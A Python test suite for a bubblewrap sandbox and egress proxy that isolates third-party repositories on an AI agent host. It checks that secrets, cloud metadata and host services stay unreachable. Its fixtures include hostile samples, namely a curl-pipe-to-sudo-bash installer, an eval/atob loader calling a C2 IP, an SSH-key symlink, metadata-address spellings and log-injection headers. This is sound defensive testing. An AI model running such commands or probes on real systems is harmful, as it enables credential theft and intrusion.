"""Tests for host/bin/ra-sandbox (third-party repos in bubblewrap) and its lib/sandbox_*.py helpers.

Offline: no test needs the internet. The sandbox tests run real bubblewrap and are skipped where
it can't create namespaces (e.g. GitHub's runners); on the agent host they all run. They prove:
- ~/.ssh, ~/.claude, /srv/agent/secrets, other ~/sandbox repos and a planted secret are invisible;
- 169.254.169.254 is unreachable with --net off AND --net on (directly and through the proxy);
- --net off has no route anywhere (loopback only);
- the proxy refuses this host's own localhost services;
- --time and --mem limits stop the command.
The proxy's allow path (a public address) is tested in-process with a stub resolver.
"""

import json
import os
import pathlib
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import unittest
from unittest import mock

from support import ROOT, load_tool

import sandbox_net
import sandbox_review

SCRIPT = ROOT / "host/bin/ra-sandbox"


def bwrap_works():
    if not shutil.which("bwrap"):
        return False
    r = subprocess.run(["bwrap", "--unshare-all", "--ro-bind", "/", "/", "--", "true"], capture_output=True)
    return r.returncode == 0


BWRAP = bwrap_works()


class SandboxTraceTest(unittest.TestCase):
    def test_fetch_review_and_run_are_traced_without_arguments(self):
        sandbox = load_tool("ra-sandbox")
        with mock.patch.dict(os.environ, {"RA_TRACE_ID": "t_12345678"}), \
                mock.patch.object(sandbox.tracing, "append") as append, \
                mock.patch.object(sandbox, "cmd_review", return_value=0), \
                mock.patch.object(sandbox, "cmd_run", return_value=17), \
                mock.patch.object(sandbox, "die", side_effect=SystemExit(2)):
            with self.assertRaises(SystemExit):
                sandbox.main(["fetch", "refused.example/private"])
            self.assertEqual(sandbox.main(["review", "/private/review"]), 0)
            self.assertEqual(sandbox.main(["run", "/private/run", "--", "private-command"]), 17)
        events = [call.args[1] for call in append.call_args_list]
        self.assertEqual([(e["action"], e["outcome"], e["reason"]) for e in events],
                         [("sandbox.fetch", "refused", "policy_refused"), ("sandbox.review", "ok", None),
                          ("sandbox.run", "error", "command_failed")])
        self.assertTrue(all(e["trace_id"] == "t_12345678" and e["meta"] == {} for e in events))
        self.assertNotIn("private", json.dumps(events))


class AddressPolicyTest(unittest.TestCase):
    def test_metadata_private_and_local_refused(self):
        for ip in ("169.254.169.254", "fd00:ec2::254", "::ffff:169.254.169.254", "64:ff9b::a9fe:a9fe",
                   "10.0.0.2", "172.31.0.2", "192.168.1.1", "127.0.0.1", "::1", "0.0.0.0", "100.64.0.1",
                   "224.0.0.1", "fe80::1", "not-an-ip"):
            with self.subTest(ip=ip):
                self.assertFalse(sandbox_net.address_allowed(ip))

    def test_public_allowed(self):
        for ip in ("1.1.1.1", "151.101.0.223", "2606:4700:4700::1111"):
            with self.subTest(ip=ip):
                self.assertTrue(sandbox_net.address_allowed(ip))

    def test_resolve_refuses_spellings_of_the_metadata_address(self):
        for host in ("169.254.169.254", "0xa9fea9fe", "0251.0376.0251.0376", "2852039166", "localhost", "[::1]"):
            with self.subTest(host=host), self.assertRaises(PermissionError):
                sandbox_net.resolve(host.strip("[]"), 80)

    def test_only_web_ports(self):
        with self.assertRaises(PermissionError):
            sandbox_net.resolve("1.1.1.1", 22)

    def test_parse_head(self):
        self.assertEqual(sandbox_net.parse_head(b"CONNECT pypi.org:443 HTTP/1.1\r\nHost: pypi.org:443")[:3],
                         ("CONNECT", "pypi.org", 443))
        method, host, port, up = sandbox_net.parse_head(
            b"GET http://u:p@example.org:8080/a?b HTTP/1.1\r\nHost: example.org\r\nProxy-Connection: keep-alive")
        self.assertEqual((method, host, port), ("GET", "example.org", 8080))
        self.assertEqual(up, b"GET /a?b HTTP/1.1\r\nHost: example.org")
        with self.assertRaises(ValueError):
            sandbox_net.parse_head(b"GET /relative HTTP/1.1")
        # Hosts must be a DNS name or an IP literal: no control characters to forge net.log lines.
        for bad in (b"CONNECT evil\n12:00:00 ALLOW x:443 HTTP/1.1", b"CONNECT a\tb:443 HTTP/1.1",
                    b"CONNECT x\x1b[2J:443 HTTP/1.1", b"CONNECT x:44a HTTP/1.1", b"conn\nect x:443 HTTP/1.1"):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                sandbox_net.parse_head(bad)
        self.assertEqual(sandbox_net.parse_head(b"CONNECT [2001:db8::1]:443 HTTP/1.1")[1], "2001:db8::1")

    def test_printable(self):
        self.assertEqual(sandbox_net.printable("a\nb\x1bc\td"), "a\\nb\\x1bc\\td")
        self.assertEqual(len(sandbox_net.printable("x" * 500)), 300)


class ProxyTest(unittest.TestCase):
    """The proxy on its Unix socket, in-process."""

    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="ra-sb-proxy-")
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.lines = []
        # An "upstream" on loopback that answers once; the stub resolver pretends it is public.
        self.up = socket.socket()
        self.up.bind(("127.0.0.1", 0))
        self.up.listen(1)
        self.addCleanup(self.up.close)
        self.port = self.up.getsockname()[1]

        def resolver(host, port):
            if host == "public.test":
                return [(socket.AF_INET, ("127.0.0.1", self.port))]
            return sandbox_net.resolve(host, port)

        self.proxy = sandbox_net.Proxy(os.path.join(self.dir, "p.sock"), log=self.lines.append, resolver=resolver).start()
        self.addCleanup(self.proxy.stop)

    def ask(self, request, upstream_reply=None):
        got = {}
        if upstream_reply is not None:
            def serve():
                c, _ = self.up.accept()
                got["req"] = c.recv(65536)
                c.sendall(upstream_reply)
                c.close()
            t = threading.Thread(target=serve, daemon=True)
            t.start()
        s = socket.socket(socket.AF_UNIX)
        s.settimeout(10)
        s.connect(os.path.join(self.dir, "p.sock"))
        s.sendall(request)
        data = b""
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
            if upstream_reply is None or upstream_reply in data:
                if b"\r\n\r\n" in data:
                    break
        s.close()
        return data, got

    def test_metadata_refused_with_403(self):
        for req in (b"CONNECT 169.254.169.254:80 HTTP/1.1\r\n\r\n", b"GET http://169.254.169.254/latest/ HTTP/1.1\r\n\r\n",
                    b"GET http://0xa9fea9fe/ HTTP/1.1\r\n\r\n", b"CONNECT [fd00:ec2::254]:80 HTTP/1.1\r\n\r\n"):
            with self.subTest(req=req):
                data, _ = self.ask(req)
                self.assertTrue(data.startswith(b"HTTP/1.1 403"), data)
        self.assertEqual(self.proxy.refused, 4)
        self.assertTrue(all("REFUSE" in ln for ln in self.lines))

    def test_public_connect_and_plain_http_relay(self):
        data, got = self.ask(b"CONNECT public.test:443 HTTP/1.1\r\n\r\nhello", b"world")
        self.assertIn(b"200 Connection established", data)
        self.assertIn(b"world", data)
        self.assertEqual(got["req"], b"hello")
        data, got = self.ask(b"GET http://public.test/x HTTP/1.1\r\nHost: public.test\r\nProxy-Connection: close\r\n\r\n",
                             b"HTTP/1.1 200 OK\r\n\r\nok")
        self.assertEqual(got["req"], b"GET /x HTTP/1.1\r\nHost: public.test\r\n\r\n")
        self.assertIn(b"ok", data)
        self.assertEqual(self.proxy.allowed, 2)

    def test_https_only_still_relays_connect_on_443(self):
        self.proxy.https_only = True
        for target in ("CONNECT public.test:80", "GET http://public.test:443/"):
            data, _ = self.ask(f"{target} HTTP/1.1\r\n\r\n".encode())
            self.assertIn(b"403 Forbidden", data)
        data, got = self.ask(b"CONNECT public.test:443 HTTP/1.1\r\n\r\nhello", b"world")
        self.assertIn(b"200 Connection established", data)
        self.assertIn(b"world", data)
        self.assertEqual(got["req"], b"hello")

    def test_malformed(self):
        data, _ = self.ask(b"HELLO\r\n\r\n")
        self.assertTrue(data.startswith(b"HTTP/1.1 400"))
        data, _ = self.ask(b"CONNECT evil\n12:00:00 ALLOW fake:443 HTTP/1.1\r\n\r\n")
        self.assertTrue(data.startswith(b"HTTP/1.1 400"))
        self.assertTrue(all("\n" not in ln and "fake" not in ln for ln in self.lines), self.lines)

    def connect_idle(self):
        s = socket.socket(socket.AF_UNIX)
        s.settimeout(5)
        s.connect(os.path.join(self.dir, "p.sock"))
        self.addCleanup(s.close)
        return s

    def test_connection_cap(self):
        before = threading.active_count()
        held = [self.connect_idle() for _ in range(sandbox_net.MAX_CONNECTIONS + 20)]
        # The extra ones are closed by the proxy (EOF), the first MAX_CONNECTIONS stay open.
        closed = 0
        for s in held[sandbox_net.MAX_CONNECTIONS:]:
            try:
                closed += s.recv(1) == b""
            except OSError:
                closed += 1
        self.assertEqual(closed, 20)
        self.assertLessEqual(threading.active_count() - before, sandbox_net.MAX_CONNECTIONS)
        self.assertEqual(self.proxy.busy, 20)
        self.assertEqual(sum("already open" in ln for ln in self.lines), 1)
        for s in held:
            s.close()

    def test_defaults_keep_tunnels_open_and_log_busy_once(self):
        """idle_timeout / log_each_busy are the browser's opt-ins; ra-sandbox keeps its behaviour."""
        self.assertIsNone(self.proxy.idle_timeout)
        self.assertFalse(self.proxy.log_each_busy)
        listener = socket.socket()
        self.addCleanup(listener.close)
        self.assertIsNone(sandbox_net.Proxy(listener=listener).idle_timeout)

    def test_head_deadline_is_total_not_per_recv(self):
        old = sandbox_net.HEAD_TIMEOUT
        sandbox_net.HEAD_TIMEOUT = 0.5
        self.addCleanup(setattr, sandbox_net, "HEAD_TIMEOUT", old)
        s = self.connect_idle()
        for _ in range(6):  # trickle a byte every 0.2 s: never idle for long, still cut off
            try:
                s.sendall(b"C")
            except OSError:
                break
            threading.Event().wait(0.2)
        self.assertEqual(s.recv(1), b"")


class AllowlistTest(unittest.TestCase):
    """allow_hosts (ra-app's per-app egress list): exact names and "*." subdomains; anything else is refused
    before DNS, and on_decision gets each decision as metadata."""

    def test_host_allowed(self):
        allow = ["api.example.com", "*.plaid.com"]
        for host in ("api.example.com", "API.Example.com", "api.example.com.", "production.plaid.com",
                     "a.b.plaid.com"):
            with self.subTest(host=host):
                self.assertTrue(sandbox_net.host_allowed(host, allow))
        for host in ("example.com", "x.api.example.com", "plaid.com", "evilplaid.com", "plaid.com.evil.net",
                     "api.example.com.evil.net", "1.2.3.4", "::1", "", "production.plaid.com..",
                     "api.example.co"):
            with self.subTest(host=host):
                self.assertFalse(sandbox_net.host_allowed(host, allow))
        self.assertFalse(sandbox_net.host_allowed("api.example.com", []))

    def test_pattern(self):
        for ok in ("production.plaid.com", "*.googleapis.com", "a-b.c0.io", "x.co.uk"):
            self.assertTrue(sandbox_net.ALLOW_PATTERN.fullmatch(ok), ok)
        for bad in ("*", "*.com", "com", "localhost", "*.*.x.com", "a.*.x.com", "X.COM", "1.2.3.4", "-a.com",
                    "a..com", "a.com.", " a.com", "a.com/x", "a_b.com"):
            self.assertIsNone(sandbox_net.ALLOW_PATTERN.fullmatch(bad), bad)

    def test_proxy_refuses_unlisted_before_dns(self):
        d = tempfile.mkdtemp(prefix="ra-sb-allow-")
        self.addCleanup(shutil.rmtree, d, True)
        up = socket.socket()
        up.bind(("127.0.0.1", 0))
        up.listen(1)
        self.addCleanup(up.close)
        looked_up, decisions = [], []

        def resolver(host, port):
            looked_up.append(host)
            return [(socket.AF_INET, ("127.0.0.1", up.getsockname()[1]))]

        proxy = sandbox_net.Proxy(os.path.join(d, "p.sock"), resolver=resolver, allow_hosts=["api.example.com"],
                                  on_decision=lambda *a: decisions.append(a)).start()
        self.addCleanup(proxy.stop)

        def ask(req):
            s = socket.socket(socket.AF_UNIX)
            s.settimeout(10)
            s.connect(os.path.join(d, "p.sock"))
            s.sendall(req)
            data = s.recv(65536)
            s.close()
            return data

        for req in (b"CONNECT evil.example.net:443 HTTP/1.1\r\n\r\n", b"GET http://evil.example.net/x HTTP/1.1\r\n\r\n",
                    b"CONNECT 93.184.216.34:443 HTTP/1.1\r\n\r\n"):
            with self.subTest(req=req):
                data = ask(req)
                self.assertTrue(data.startswith(b"HTTP/1.1 403"), data)
                self.assertIn(b"not on the allowlist", data)
        self.assertEqual(looked_up, [], "an unlisted host is never even resolved")
        self.assertIn(b"200 Connection established", ask(b"CONNECT API.example.com:443 HTTP/1.1\r\n\r\n"))
        self.assertEqual(looked_up, ["API.example.com"])
        ask(b"HELLO\r\n\r\n")
        self.assertEqual(decisions, [(False, "evil.example.net", "not_listed"), (False, "evil.example.net", "not_listed"),
                                     (False, "93.184.216.34", "not_listed"), (True, "API.example.com", "allowed"),
                                     (False, None, "malformed")])
        self.assertTrue(all(r in sandbox_net.DECISION_REASONS for _, _, r in decisions))
        self.assertEqual((proxy.allowed, proxy.refused), (1, 4))

    def test_without_allowlist_nothing_changes(self):
        d = tempfile.mkdtemp(prefix="ra-sb-allow-")
        self.addCleanup(shutil.rmtree, d, True)
        proxy = sandbox_net.Proxy(os.path.join(d, "p.sock"))
        proxy.stop()
        self.assertIsNone(proxy.allow_hosts)
        self.assertIsNone(proxy.on_decision)


class FakeRepoMixin:
    def make_root(self):
        self.base = pathlib.Path(tempfile.mkdtemp(prefix="ra-sb-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.root = self.base / "sandbox"
        self.repo = self.root / "octo__demo"
        self.repo.mkdir(parents=True)
        (self.repo / "hello.sh").write_text("echo hello from the repo\n")
        (self.repo / ".git").mkdir()
        (self.repo / ".git" / "config").write_text("[core]\n")
        (self.root / "other__repo").mkdir()
        (self.root / "other__repo" / "private.txt").write_text("other clone\n")
        # A "secret" next to the sandbox root, like ~/.ssh next to ~/sandbox.
        (self.base / ".ssh").mkdir()
        (self.base / ".ssh" / "id_test").write_text("SECRET-KEY\n")
        self.write_meta(reviewed=True)

    def write_meta(self, reviewed):
        (self.root / ".meta").mkdir(exist_ok=True)
        (self.root / ".meta" / "octo__demo.json").write_text(json.dumps(
            {"url": "https://github.com/octo/demo", "ref": None, "sha": "0" * 40, "fetched_at": "x",
             "reviewed_at": "y" if reviewed else None, "runs": 0}))

    def tool(self, *args, timeout=60, **env):
        e = dict(os.environ, RA_SANDBOX_ROOT=str(self.root), RA_SANDBOX_NO_SYSTEMD="1", **env)
        return subprocess.run([sys.executable, str(SCRIPT), *args], capture_output=True, text=True, env=e,
                              timeout=timeout)


class CliTest(FakeRepoMixin, unittest.TestCase):
    def setUp(self):
        self.make_root()
        self.mod = load_tool("ra-sandbox")

    def test_github_urls(self):
        p = self.mod.parse_github
        self.assertEqual(p("https://github.com/octo/demo"), ("octo", "demo"))
        self.assertEqual(p("github.com/octo/demo.git"), ("octo", "demo"))
        self.assertEqual(p("https://github.com/octo/my.lib/"), ("octo", "my.lib"))
        for bad in ("git@github.com:octo/demo.git", "https://gitlab.com/octo/demo", "http://github.com/o/r",
                    "https://github.com/octo/..", "https://github.com/octo/demo/tree/main", "https://github.com/-x/y",
                    "https://github.com.evil.io/o/r", "file:///etc"):
            with self.subTest(bad=bad), self.assertRaises(self.mod.Refused):
                p(bad)

    def test_git_env_has_no_credentials_or_config(self):
        env = self.mod.git_env("/tmp/x")
        self.assertEqual(env["GIT_CONFIG_GLOBAL"], "/dev/null")
        self.assertEqual(env["GIT_TERMINAL_PROMPT"], "0")
        self.assertEqual(env["GIT_ALLOW_PROTOCOL"], "https")
        self.assertNotIn("SSH_AUTH_SOCK", env)
        self.assertNotIn("GH_TOKEN", env)

    def test_run_refuses_dirs_outside_the_sandbox_root(self):
        for d in (str(self.base), str(self.base / ".ssh"), str(self.root), str(self.root / ".meta"),
                  str(self.repo / ".."), "/etc"):
            with self.subTest(d=d):
                r = self.tool("run", d, "--", "true")
                self.assertEqual(r.returncode, 2, r.stderr)
        link = self.root / "evil__link"
        link.symlink_to(self.base)
        self.assertEqual(self.tool("run", str(link), "--", "true").returncode, 2)

    def test_run_refuses_unreviewed_repo(self):
        self.write_meta(reviewed=False)
        r = self.tool("run", str(self.repo), "--", "true")
        self.assertEqual(r.returncode, 2)
        self.assertIn("never reviewed", r.stderr)

    def test_run_needs_a_command(self):
        self.assertEqual(self.tool("run", str(self.repo)).returncode, 2)

    def test_fetch_refuses_bad_urls_without_network(self):
        r = self.tool("fetch", "git@github.com:octo/demo.git")
        self.assertEqual(r.returncode, 2)
        self.assertFalse((self.root / "octo__demo.git").exists())

    def test_review_marks_reviewed(self):
        self.write_meta(reviewed=False)
        r = self.tool("review", "octo__demo")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("hello.sh: shell script", r.stdout)
        self.assertTrue(json.loads((self.root / ".meta/octo__demo.json").read_text())["reviewed_at"])
        self.assertTrue((self.root / ".meta/octo__demo.review.txt").is_file())

    def test_limits_without_systemd(self):
        os.environ["RA_SANDBOX_NO_SYSTEMD"] = "1"
        try:
            prefix, how = self.mod.limit_prefix(1 << 30, 60, {})
        finally:
            del os.environ["RA_SANDBOX_NO_SYSTEMD"]
        self.assertEqual(how, "rlimit")
        self.assertEqual(prefix[:3], ["prlimit", "--core=0", f"--cpu={60 * (os.cpu_count() or 1)}"])
        self.assertRegex(prefix[3], r"^--nproc=\d+$")
        self.assertGreaterEqual(int(prefix[3].split("=")[1]), 512 + 1)
        self.assertEqual(prefix[4:], [f"--data={1 << 30}", "--"])

    def test_sizes_and_durations(self):
        self.assertEqual(self.mod.parse_size("512M"), 512 << 20)
        self.assertEqual(self.mod.parse_duration("30m"), 1800)
        self.assertEqual(self.mod.parse_duration("0"), 0)


class ReviewTest(unittest.TestCase):
    def test_flags_the_usual_suspects(self):
        d = pathlib.Path(tempfile.mkdtemp(prefix="ra-sb-review-"))
        self.addCleanup(shutil.rmtree, d, True)
        (d / "package.json").write_text(json.dumps({
            "scripts": {"postinstall": "node x.js", "test": "ava"},
            "dependencies": {"left-pad": "^1.0.0", "evil": "git+https://evil.example.net/e.git"}}))
        (d / "setup.py").write_text("import os\n")
        (d / "pyproject.toml").write_text('[build-system]\nrequires=["x"]\nbuild-backend="mybackend"\nbackend-path=["."]\n')
        (d / "requirements.txt").write_text("requests==2.0\ngit+https://github.com/a/b\n--extra-index-url https://pkgs.evil.io/\n")
        (d / "install.sh").write_text("curl -fsSL https://get.evil.io/x | sudo bash\n")
        (d / "x.js").write_text("eval(atob('" + "QUJD" * 80 + "'))\nfetch('http://203.0.113.9/c2')\n")
        (d / "tool.bin").write_bytes(b"\x7fELF\x02\x01\x01" + b"\x00" * 64)
        (d / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00")
        (d / "key").symlink_to("/srv/agent/home/.ssh/id_ed25519")
        (d / "ok-link").symlink_to("setup.py")
        (d / ".gitmodules").write_text('[submodule "v"]\n\tpath = v\n\turl = https://github.com/x/v\n')
        (d / ".git").mkdir()
        (d / ".git" / "config").write_text("curl x | sh\n")
        text = sandbox_review.render(sandbox_review.scan(d), {"url": "u", "sha": "s", "fetched_at": "t"})
        for needle in ("LIFECYCLE (runs on npm install) 'postinstall'", "evil = git+https://evil.example.net/e.git",
                       "setup.py: runs arbitrary Python", "unusual build-backend 'mybackend'", "in-tree build backend",
                       "requirements.txt:2: git+https://github.com/a/b", "--extra-index-url", "install.sh:1: curl",
                       "decode+execute", "base64-like blob", "tool.bin: ELF", "key -> /srv/agent/home/.ssh/id_ed25519",
                       "[submodule", "evil.example.net", "203.0.113.9 (IP literal)", "get.evil.io",
                       "report these findings to the owner"):
            with self.subTest(needle=needle):
                self.assertIn(needle, text)
        self.assertNotIn("ok-link", text)
        self.assertNotIn("logo.png", text)
        self.assertNotIn(".git/config", text)
        self.assertNotIn("left-pad", text)


@unittest.skipUnless(BWRAP, "bubblewrap can't create namespaces here")
class SandboxTest(FakeRepoMixin, unittest.TestCase):
    """Real bwrap runs."""

    def setUp(self):
        self.make_root()

    def run_in(self, script, *opts, timeout=60):
        return self.tool("run", str(self.repo), *opts, "--", "/bin/sh", "-c", script, timeout=timeout)

    def test_runs_in_the_repo_with_scratch_home(self):
        r = self.run_in('pwd; echo "$HOME $PIP_CACHE_DIR $npm_config_cache"; sh hello.sh; echo built > out.txt; '
                        'mkdir -p "$PIP_CACHE_DIR" && touch "$PIP_CACHE_DIR/x"; touch /usr/x 2>/dev/null || echo ro-usr')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("/work\n/home/sandbox /home/sandbox/.cache/pip /home/sandbox/.npm\nhello from the repo", r.stdout)
        self.assertIn("ro-usr", r.stdout)
        self.assertEqual((self.repo / "out.txt").read_text(), "built\n")
        self.assertTrue((self.root / ".scratch/octo__demo/home/.cache/pip/x").exists())

    def test_git_dir_is_read_only_and_never_a_symlink(self):
        r = self.run_in('echo "[core] fsmonitor = evil" >> .git/config 2>/dev/null || echo ro-git; cat .git/config')
        self.assertIn("ro-git", r.stdout)
        self.assertEqual((self.repo / ".git/config").read_text(), "[core]\n")
        shutil.rmtree(self.repo / ".git")
        (self.repo / ".git").symlink_to(self.base / ".ssh")
        r = self.run_in("cat .git/id_test")
        self.assertEqual(r.returncode, 2)
        self.assertIn("not a directory", r.stderr)
        self.assertNotIn("SECRET-KEY", r.stdout)

    def test_secrets_and_other_clones_are_invisible(self):
        home = pathlib.Path.home()
        paths = [home / ".ssh", home / ".claude", home / ".codex", home / "workspace", home / "agent-memory",
                 home / ".aws", "/srv/agent/secrets", "/srv/agent/home", "/etc/remote-agent", "/opt/remote-agent",
                 "/usr/local/bin/tg-send", self.base / ".ssh/id_test", self.root / "other__repo/private.txt",
                 self.root / ".meta", "/etc/shadow", "/root"]
        checks = "; ".join(f'if [ -e "{p}" ] || cat "{p}" 2>/dev/null; then echo "VISIBLE {p}"; fi' for p in paths)
        r = self.run_in(checks + "; cat /etc/passwd; env")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("VISIBLE", r.stdout)
        self.assertNotIn("SECRET-KEY", r.stdout)
        self.assertNotIn("other clone", r.stdout)
        self.assertNotIn("agent:x", r.stdout)
        for var in ("AWS_", "GH_TOKEN", "GITHUB_TOKEN", "SSH_AUTH_SOCK", "RA_CHAT_ID", "CLAUDE_CONFIG_DIR"):
            self.assertNotIn(var, r.stdout)

    PROBE = ("import socket,sys\n"
             "for host, port in [('169.254.169.254', 80), ('1.1.1.1', 443), ('8.8.8.8', 53)]:\n"
             "    s = socket.socket(); s.settimeout(3)\n"
             "    try:\n"
             "        s.connect((host, port)); print('CONNECTED', host)\n"
             "    except OSError as e:\n"
             "        print('blocked', host, e.errno)\n"
             "print('ifaces', sorted(n for _, n in socket.if_nameindex()))\n")

    def test_net_off_blocks_all_egress_and_metadata(self):
        r = self.tool("run", str(self.repo), "--", "/usr/bin/python3", "-I", "-c", self.PROBE)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("CONNECTED", r.stdout)
        self.assertEqual(r.stdout.count("blocked"), 3)
        self.assertIn("ifaces ['lo']", r.stdout)

    def test_net_on_still_blocks_metadata_and_host_localhost(self):
        # A service on the host's loopback (like the MCP servers) must stay unreachable too.
        srv = socket.socket()
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        self.addCleanup(srv.close)
        port = srv.getsockname()[1]
        probe = self.PROBE + (
            "import urllib.request, urllib.error, os\n"
            "for url in ['http://169.254.169.254/latest/meta-data/', 'http://0xa9fea9fe/', "
            f"'http://localhost.localdomain:{port}/', 'http://[fd00:ec2::254]/']:\n"
            "    try:\n"
            "        urllib.request.urlopen(url, timeout=5); print('REACHED', url)\n"
            "    except urllib.error.HTTPError as e:\n"
            "        print('proxy', e.code, url)\n"
            "    except Exception as e:\n"
            "        print('error', url, e)\n"
            "print('proxy env', os.environ['https_proxy'])\n")
        r = self.tool("run", str(self.repo), "--net", "on", "--", "/usr/bin/python3", "-I", "-c", probe)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("CONNECTED", r.stdout)
        self.assertNotIn("REACHED", r.stdout)
        self.assertIn("ifaces ['lo']", r.stdout)
        # All four refused (the localhost one also by the port rule; resolve() tests the loopback check itself).
        self.assertEqual(r.stdout.count("proxy 403"), 4, r.stdout)
        self.assertIn("proxy env http://127.0.0.1:3128", r.stdout)
        self.assertIn("refused", r.stderr)
        log = (self.root / ".scratch/octo__demo/net.log").read_text()
        self.assertIn("REFUSE GET 169.254.169.254:80", log)
        self.assertNotIn("ALLOW", log)

    def test_time_limit(self):
        r = self.run_in("sleep 30", "--time", "2s", timeout=30)
        self.assertEqual(r.returncode, 124)

    def test_memory_limit(self):
        r = self.tool("run", str(self.repo), "--mem", "128M", "--", "/usr/bin/python3", "-I", "-c",
                      "b = bytearray(512 * 1024 * 1024); print('ALLOCATED')")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("ALLOCATED", r.stdout)


if __name__ == "__main__":
    unittest.main()
